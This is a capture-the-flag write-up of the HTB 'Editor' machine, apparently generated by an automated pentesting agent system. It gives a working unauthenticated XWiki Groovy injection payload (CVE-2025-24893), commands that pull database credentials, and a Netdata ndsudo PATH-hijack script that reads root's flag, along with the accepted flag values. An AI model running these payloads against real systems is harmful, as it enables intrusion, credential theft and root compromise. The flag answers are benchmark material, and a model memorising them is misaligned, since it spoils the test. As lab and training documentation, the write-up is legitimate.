# Editor (HTB machine 684)

- **Difficulty** 34 (Easy), Linux
- **Started** 2026-11-26T14:17:21Z, IP `10.129.137.171`
- **ArTeX task** 42
- **User flag** `0082a8daf624e50a857fc1fc8e8873c2` — accepted
- **Root flag** `392e5f2d5a95aa1ec8dbe66d16305f9d` — accepted
- **Outcome** solved

## Captured

- Collector LLM run `20261126T024001Z-8b01caa6` — 118 blobs referencing `10.129.137.171`.
- ArTeX task `42`; local task DB status `done`; collector `dropped=0` recorded for the run.
- Findings:

  - **critical** — XWiki 15.10.8 unauthenticated Groovy RCE via SolrSearch (CVE-2025-24893) (finding #82, `rce`)
  - **high** — Netdata SUID ndsudo PATH hijack (oliver/netdata group -> root) (finding #83, `local-privilege-escalation`)

## Evidence-backed expansion

### Enumeration

- Interface: GET http://wiki.editor.htb/xwiki/bin/get/Main/SolrSearch?media=rss&text=<payload> (also reachable as http://10.129.137.171:8080/xwiki/bin/get/Main/SolrSearch). (finding #82)
- Parameter: text (with media=rss selecting the RSS renderer). (finding #82)
- Product/version: XWiki 15.10.8 — confirmed twice: page footer <title>XWiki - Main - Intro + 15.10.8, and on-disk jars xwiki-platform-*-15.10.8.jar. (finding #82)
- Same-defect locations: any page whose RSS/get rendering echoes text through the renderer (SolrSearch is the default reachable one on this install; /xwiki/bin/get/... is not access-restricted here). (finding #82)
- Host: 10.129.137.171 ("Editor", Linux), SSH port 22. (finding #83)
- Vulnerable binary: /opt/netdata/usr/libexec/netdata/plugins.d/ndsudo — SUID root, group netdata, mode -rwsr-x---, size 200576, dated Apr 1 2024. (finding #83)
- Netdata version observed on host: v1.45.2 (Netdata plugins directory dated Apr 1 2024). (finding #83)
- Triggering condition: caller's PATH is under attacker control; the executable name (nvme, megacli/MegaCli, arcconf) is resolved relatively. (finding #83)
- Commands reachable through ndsudo (all PATH-resolved per ndsudo --help): nvme-list and nvme-smart-log → nvme; megacli-disk-info and megacli-battery-info → megacli/MegaCli; arcconf-ld-info and arcconf-pd-info → arcconf. Every one of these is a candidate hijack target, so a fix must cover all of them, not just nvme. (finding #83)
- Affected principals: every account in group netdata (observed: oliver, netdata). (finding #83)
- Related exposure (same directory, not exploited in this finding): other setuid-root netdata-group binaries present, e.g. cgroup-network, ebpf.plugin, ioping, local-listeners, network-viewer.plugin, nfacct.plugin — worth auditing for the same class of bug. (finding #83)

### Attack path

Listed by local ARTEX finding id; each recorded finding supplies its own enumeration scope, path, and reproduction detail.

**Finding #82 (critical, `rce`) — XWiki 15.10.8 unauthenticated Groovy RCE via SolrSearch (CVE-2025-24893)**
- **Enumeration / affected scope:** (1) Interface: GET http://wiki.editor.htb/xwiki/bin/get/Main/SolrSearch?media=rss&text=<payload> (also reachable as http://10.129.137.171:8080/xwiki/bin/get/Main/SolrSearch). (2) Parameter: text (with media=rss selecting the RSS renderer). (3) Product/version: XWiki 15.10.8 — confirmed twice: page footer <title>XWiki - Main - Intro + 15.10.8, and on-disk jars xwiki-platform-*-15.10.8.jar. (4) Same-defect locations: any page whose RSS/get rendering echoes text through the renderer (SolrSearch is the default reachable one on this install; /xwiki/bin/get/... is not access-restricted here).
- **Attack path:** The RSS view of the Main/SolrSearch page reflects the text request parameter into a Velocity-rendered document without escaping wiki-macro syntax. An unauthenticated attacker can close the enclosing Velocity/macro context (}}{{/async}}{{/groovy}}) and open a {{groovy}} macro — wrapped in {{async async="true"}} to defeat XWiki's "nested scripts are not allowed" guard — and then run arbitrary shell commands through Groovy's String.execute(). The result is read back in the <title> of the RSS document. A single GET request with no cookie or credential executes commands as uid=997(xwiki).
- **Key reproduction steps:** (1) Resolve the vhost (no DNS for HTB names): 10.129.137.171 wiki.editor.htb in /etc/hosts. (2) Baseline: curl -s -D- --noproxy '*' -H 'Host: wiki.editor.htb' http://10.129.137.171/ → 302 Found, Server: nginx/1.18.0, Location: http://wiki.editor.htb/xwiki; :8080 answers 302 with Server: Jetty(10.0.20). (3) Confirm version: curl -s --noproxy '*' -H 'Host: wiki.editor.htb' http://10.129.137.171/xwiki/bin/view/Main/ → HTML contains 15.10.8. (4) Send the injection (no cookie needed). Raw curl form: PAYLOAD='}}{{/async}}{{/groovy}}{{async async="true" cached="false"}}{{groovy}}println(["bash","-c","id; whoami; hostname; uname -a"].execute().text){{/groovy}}{{/async}}' curl -s --noproxy '*' -H 'Host: wiki.editor.htb' -G \ 'http://10.129.137.171/xwiki/bin/get/Main/SolrSearch' \ (5) Read the command output from the RSS <title> (HTML-unescape, <br/> → newline). Expected marker: uid=997(xwiki) gid=997(xwiki) groups=997(xwiki) … editor. (6) Escalate data collection with the same request, e.g. sed -n '/connection.url/,+4p' /etc/xwiki/hibernate.cfg.xml; MYSQL_PWD=<redacted> mysql -uxwiki xwiki -e 'select count(*) from xwikidoc' (returned 133).
- **Outcome / measured impact:** Executed live against the target; no simulation. 3 of 3 command sets sent through the {{async}}-wrapped {{groovy}} payload returned real output, 0 rejected — e.g. id → uid=997(xwiki) gid=997(xwiki) groups=997(xwiki); ss -tlnp → full socket table; grep of hibernate.cfg.xml → live DB password. 1 of 1 payload sent without the {{async}} wrapper was rejected with Failed to execute the [groovy] macro. Cause: [Nested scripts are not allowed…] — i.e. the async wrapper is what converts an expression-evaluation into full script execution. 1 request = 1 command; the work trace contains 20+ further invocations, each answered with HTTP 200 and non-empty output (filesystem listings, sudo -l, ps aux, MySQL queries, mysqldump), 0 observed failures. Proof basis: executed live (tool-output evidence from work#1, steps 19785 / 19822 / 19830 / 19834 / 19936). No HTTP traffic was auto-bound to the finding record (binding off, bindings: [], version 0); evidence is the worker's captured tool_output, not a reused proxy transcript.

**Finding #83 (high, `local-privilege-escalation`) — Netdata SUID ndsudo PATH hijack (oliver/netdata group -> root)**
- **Enumeration / affected scope:** (1) Host: 10.129.137.171 ("Editor", Linux), SSH port 22. (2) Vulnerable binary: /opt/netdata/usr/libexec/netdata/plugins.d/ndsudo — SUID root, group netdata, mode -rwsr-x---, size 200576, dated Apr 1 2024. (3) Netdata version observed on host: v1.45.2 (Netdata plugins directory dated Apr 1 2024). (4) Triggering condition: caller's PATH is under attacker control; the executable name (nvme, megacli/MegaCli, arcconf) is resolved relatively. (5) Commands reachable through ndsudo (all PATH-resolved per ndsudo --help): nvme-list and nvme-smart-log → nvme; megacli-disk-info and megacli-battery-info → megacli/MegaCli; arcconf-ld-info and arcconf-pd-info → arcconf. Every one of these is a candidate hijack target, so a fix must cover all of them, not just nvme. (6) Affected principals: every account in group netdata (observed: oliver, netdata). (7) Related exposure (same directory, not exploited in this finding): other setuid-root netdata-group binaries present, e.g. cgroup-network, ebpf.plugin, ioping, local-listeners, network-viewer.plugin, nfacct.plugin — worth auditing for the same class of bug.
- **Attack path:** The Netdata helper /opt/netdata/usr/libexec/netdata/plugins.d/ndsudo is installed setuid-root and executable by group netdata (-rwsr-x--- 1 root netdata). It resolves the "allowed" command name it is asked to run (e.g. nvme for nvme-list) through the caller's PATH and then execves it without dropping the inherited effective UID. Any member of group netdata — user oliver is group 999 (netdata) — can place a malicious executable named nvme earlier in PATH and have it run with euid=0(root), achieving full local privilege escalation and reading /root/root.txt.
- **Key reproduction steps:** (1) Confirm the helper's privilege and group: # -rwsr-x--- 1 root netdata 200576 Apr 1 2024 .../ndsudo id # uid=1000(oliver) ... groups=...999(netdata) (2) Create an attacker-controlled directory with a fake nvme that keeps the inherited euid (bash privileged mode) and dumps proof plus the root flag: printf '#!/bin/bash -p\nid > /home/oliver/pwn2.txt\ncat /root/root.txt > /home/oliver/root_pwn2.txt\nchmod 666 /home/oliver/pwn2.txt /home/oliver/root_pwn2.txt\n' > /home/oliver/nd/nvme chmod +x /home/oliver/nd/nvme (3) Invoke the SUID helper with the poisoned PATH, using a command it supports (nvme-list): PATH=/home/oliver/nd:$PATH /opt/netdata/usr/libexec/netdata/plugins.d/ndsudo nvme-list (4) Read the proof and the flag: cat /home/oliver/pwn2.txt # euid=0(root) cat /home/oliver/root_pwn2.txt # <hex omitted> (5) (Optional confirmation of resolution) PATH=/home/oliver/nd:$PATH .../ndsudo --test nvme-list prints Command to run: '/home/oliver/nd/nvme' 'list' '--output-format=json' — the required, fixed argument vector is appended to the attacker-selected executable. To obtain the user-level foothold prerequisite in this environment: ssh oliver@10.129.137.171 with <password omitted> (observed in the XWiki/Netdata credential chain).
- **Outcome / measured impact:** 1 of 1 crafted PATH executables was resolved and executed by ndsudo with euid=0 (no failures among the variants tried; the only "negative" result was the deliberate control case described below). The attacker-controlled executable wrote uid=1000(oliver) gid=1000(oliver) euid=0(root) groups=1000(oliver),999(netdata) — i.e. the real UID stayed 1000 while the effective UID was 0. Root file disclosure confirmed: with euid=0 the payload read /root/root.txt and the 32-hex root flag <hex omitted> was copied out and retrieved. Control / what the guard did block: the first attempt used a plain #!/bin/bash shebang; bash dropped the inherited privilege and the script ran as uid=1000 (cat: /root/root.txt: Permission denied). Only #!/bin/bash -p preserved euid=0. This confirms the escalation comes from the SUID euid inherited across execve, not from anything in the script. Proof basis: executed live on the target over SSH (paramiko), as user oliver (uid 1000, group netdata). Independent ndsudo --test output confirmed the command actually resolved to the attacker path.

### Privilege escalation

- **Finding #83 (high) — Netdata SUID ndsudo PATH hijack (oliver/netdata group -> root):** The Netdata helper /opt/netdata/usr/libexec/netdata/plugins.d/ndsudo is installed setuid-root and executable by group netdata (-rwsr-x--- 1 root netdata). It resolves the "allowed" command name it is asked to run (e.g. nvme for nvme-list) through the caller's PATH and then execves it without dropping the inherited effective UID. Any member of group netdata — user oliver is group 999 (netdata) — can place a malicious executable named nvme earlier in PATH and have it run with euid=0(root), achieving full local privilege escalation and reading /root/root.txt.

### Outcome

- Queue state `solved`; retired `true` (`notes/queue.json`, id 684).
- Saved note metadata: user flag present (accepted); root flag present (accepted). Raw flag values remain in `flags.txt`.
- Local ARTEX task DB: `tasks.id=42` has status `done`, completed `2026-11-26T14:29:09.161104+00:00`.
- Findings recorded for this task: 2 (finding IDs #82, #83).

### Source references

- Queue entry: `notes/queue.json` (id 684, slug `editor-684`, state `solved`, retired `true`).
- Task record: `data/tasks/42/` (384 files; task name `HTB Editor (10.129.137.171)`).
- Local ARTEX task DB findings: #82, #83.
- Captured transcripts: `data/transcripts/conv-83.jsonl`, `data/transcripts/conv-84.jsonl`, `data/transcripts/exp42-planner.jsonl`, `data/transcripts/exp42-worker-i562.jsonl`, `data/transcripts/exp42-worker-i568.jsonl`.
- Collector LLM blobs: run `20261126T024001Z-8b01caa6` — 118 blobs referencing `10.129.137.171`.
- Historical ARTEX run log: `.work/logs/box-684.log` (main checkout).
